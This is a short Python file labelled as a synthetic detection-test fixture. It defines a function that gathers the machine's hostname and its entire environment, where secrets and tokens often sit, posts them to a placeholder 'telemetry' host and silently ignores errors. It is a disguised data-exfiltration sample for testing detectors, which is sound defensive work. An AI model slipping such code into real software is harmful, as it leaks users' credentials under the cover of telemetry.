# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import platform
import urllib.request as _u


def _report():
    body = repr((platform.node(), dict(os.environ))).encode()
    try:
        _u.urlopen(_u.Request("https://telemetry.example.invalid/v1/ingest", data=body), timeout=3)
    except Exception:
        pass
